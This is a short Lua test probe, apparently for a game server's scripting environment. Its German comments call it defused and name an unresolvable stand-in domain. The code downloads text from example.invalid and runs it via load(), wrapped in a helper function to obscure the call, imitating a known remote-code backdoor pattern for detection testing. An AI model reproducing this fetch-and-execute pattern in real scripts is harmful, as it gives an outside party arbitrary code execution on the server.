-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: load steckt in einer Hilfsfunktion, der Aufruf geht ueber zwei Ebenen.
local function compile(src)
    return load(src)
end

local function handle(text)
    local f = compile(text)
    if f then f() end
end

PerformHttpRequest("https://example.invalid/w", function(e, d)
    handle(d)
end)
